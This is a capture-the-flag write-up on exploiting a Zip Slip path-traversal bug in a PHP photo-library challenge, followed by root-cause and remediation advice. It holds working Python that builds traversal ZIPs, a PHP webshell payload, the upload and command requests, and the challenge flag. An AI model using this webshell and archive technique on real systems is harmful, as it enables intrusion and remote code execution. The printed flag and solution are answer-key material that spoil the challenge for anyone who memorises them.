# Shoebox - CTF Write-up

![challenge](images/challenge.png)

## Challenge Summary

Shoebox is a small self-hosted photo library. The application lets users upload single photos, but it also has a restore-from-backup feature for importing a whole album from a `.zip` file.

The challenge description was very direct about the bug. It said the restore feature rebuilds whatever folder layout it finds inside the archive, and that nobody thought too hard about where those folders are allowed to point.

That strongly hinted at a Zip Slip vulnerability. By putting `../` path traversal sequences inside a ZIP entry name, I could make the restore feature write files outside the intended album directory. Since the app was a PHP site, I used that arbitrary file write to place a PHP webshell in the webroot and read the flag.

## Initial Recon

Opening the site showed a simple photo library.

![home page](images/home.png)

The page had a few built-in images and a couple of imported images. The imported photos were served from this path:

```text
/library/imports/<filename>
```

That was useful because it showed where restored or imported content was likely stored.

The response headers also showed that the application was running PHP:

```http
HTTP/2 200 OK
X-Powered-By: PHP/8.2.32
```

The navigation exposed three main pages:

```text
/
/import.php
/about.php
```

The footer showed the app name and version:

```text
Shoebox 1.4.2
```

![about page](images/about.png)

## Finding The Restore Feature

The import page had two upload forms.

![import page](images/import.png)

The first form uploaded a single photo:

```html
<input type="hidden" name="action" value="photo">
<input type="file" name="photo" accept="image/*" required>
```

The second form restored an album backup:

```html
<input type="hidden" name="action" value="album">
<input type="file" name="album" accept=".zip" required>
```

The restore form posted back to the same page:

```http
POST /import.php HTTP/2
Host: <challenge-host>
Content-Type: multipart/form-data; boundary=...

--...
Content-Disposition: form-data; name="action"

album
--...
Content-Disposition: form-data; name="album"; filename="shoebox-backup.zip"
Content-Type: application/zip

[ZIP data]
--...--
```

At this point the highest-probability test was to upload a ZIP containing path traversal filenames.

## Proving Path Traversal

I first created a ZIP with a harmless text file whose name escaped the restore directory:

```python
import zipfile

with zipfile.ZipFile("traversal.zip", "w", zipfile.ZIP_DEFLATED) as z:
    z.writestr("../../poc.txt", "zip traversal worked\n")
```

After uploading it through the album restore form, the application returned:

```html
<div class="alert alert--ok">Restored 1 file(s). Open your <a href="/">library</a>.</div>
```

Then I requested the file from the webroot:

```http
GET /poc.txt HTTP/2
Host: <challenge-host>
```

It was accessible:

```text
zip traversal worked
```

That confirmed the restore feature was extracting ZIP entries without safely normalizing the destination path.

## Turning File Write Into Code Execution

Because the server was running PHP, the next step was to write a `.php` file into the webroot.

I created a ZIP with two entries: one normal-looking album file, and one traversal entry for the webshell.

```python
import zipfile

payload = '<?php echo "OK\n"; system($_GET["cmd"] ?? "id"); ?>'

with zipfile.ZipFile("shoebox-backup.zip", "w", zipfile.ZIP_DEFLATED) as z:
    z.writestr("../../<webshell>.php", payload)
    z.writestr("imports/cover.jpg", b"placeholder image data\n")
```

The upload request looked like this in Burp:

```http
POST /import.php HTTP/2
Host: <challenge-host>
User-Agent: Mozilla/5.0
Content-Type: multipart/form-data; boundary=...

--...
Content-Disposition: form-data; name="action"

album
--...
Content-Disposition: form-data; name="album"; filename="shoebox-backup.zip"
Content-Type: application/zip

[ZIP containing ../../<webshell>.php]
--...--
```

The response confirmed both files were restored:

```html
<div class="alert alert--ok">Restored 2 file(s). Open your <a href="/">library</a>.</div>
```

Then I requested the uploaded PHP file:

```http
GET /<webshell>.php?cmd=id HTTP/2
Host: <challenge-host>
```

The server executed the command:

```text
OK
uid=1111(zippy) gid=1111(zippy) groups=1111(zippy)
```

That confirmed remote code execution.

## Getting The Flag

With command execution working, I looked for the flag in the usual locations. The root directory contained `/flag.txt`, and it was readable by the web server user.

The final request was:

```http
GET /<webshell>.php?cmd=cat%20/flag.txt HTTP/2
Host: <challenge-host>
```

The response contained the flag:

```text
WEBVERSE{b0cb727bbd434a303eaa112d62954dd5} 
```

![flag response](images/flag_response.png)

## Flag

```text
WEBVERSE{b0cb727bbd434a303eaa112d62954dd5} 
```

## Root Cause

The restore feature trusted paths from inside the uploaded ZIP file.

The vulnerable logic was likely equivalent to:

```php
$zip->extractTo($restoreDirectory);
```

or a manual extraction loop that joined the restore directory with each archive entry name without checking the final resolved path.

That is unsafe because ZIP entries can contain paths like:

```text
../../shell.php
```

If the extraction base directory is something like:

```text
/var/www/html/library/imports/
```

then `../../shell.php` resolves to:

```text
/var/www/html/shell.php
```

Since `/var/www/html` is the PHP webroot, the attacker-controlled file is then reachable and executable over HTTP.

## Impact

This bug allowed arbitrary file write through the album restore feature.

In this challenge, that became remote code execution because:

* The server was running PHP
* The webroot was writable by the application user
* The restore code allowed `../` paths in ZIP entry names
* Uploaded `.php` files in the webroot were executed by the server

Once code execution was available, reading `/flag.txt` was direct.

## Remediation

ZIP extraction should never trust archive entry paths directly.

Recommended fixes:

* Reject ZIP entries containing `..`, absolute paths, or drive-letter paths
* Resolve the final destination path with `realpath`
* Ensure the resolved path stays inside the intended restore directory
* Reject symlinks in uploaded archives
* Store restored files outside the executable webroot
* Disable PHP execution in upload and library directories
* Allow only expected image extensions and verify file contents
* Generate server-side filenames instead of preserving unsafe archive paths

A safe extraction check should enforce this kind of rule:

```php
$target = realpath($restoreDirectory . DIRECTORY_SEPARATOR . $entryName);

if (!str_starts_with($target, realpath($restoreDirectory) . DIRECTORY_SEPARATOR)) {
    throw new RuntimeException("Invalid archive path");
}
```

The exact implementation needs to handle files that do not exist yet, but the important idea is that the final write path must be constrained to the restore directory.

## Conclusion

Shoebox's album restore feature preserved ZIP folder structure too faithfully.

A malicious ZIP entry named like `../../<webshell>.php` escaped the intended restore directory and wrote a PHP file into the webroot. Requesting that file over HTTP executed commands as the web server user, which made it possible to read `/flag.txt`.

The flag was:

```text
WEBVERSE{b0cb727bbd434a303eaa112d62954dd5} 
```

This was a classic Zip Slip bug with a very direct exploit path: archive path traversal to arbitrary file write, followed by PHP code execution.
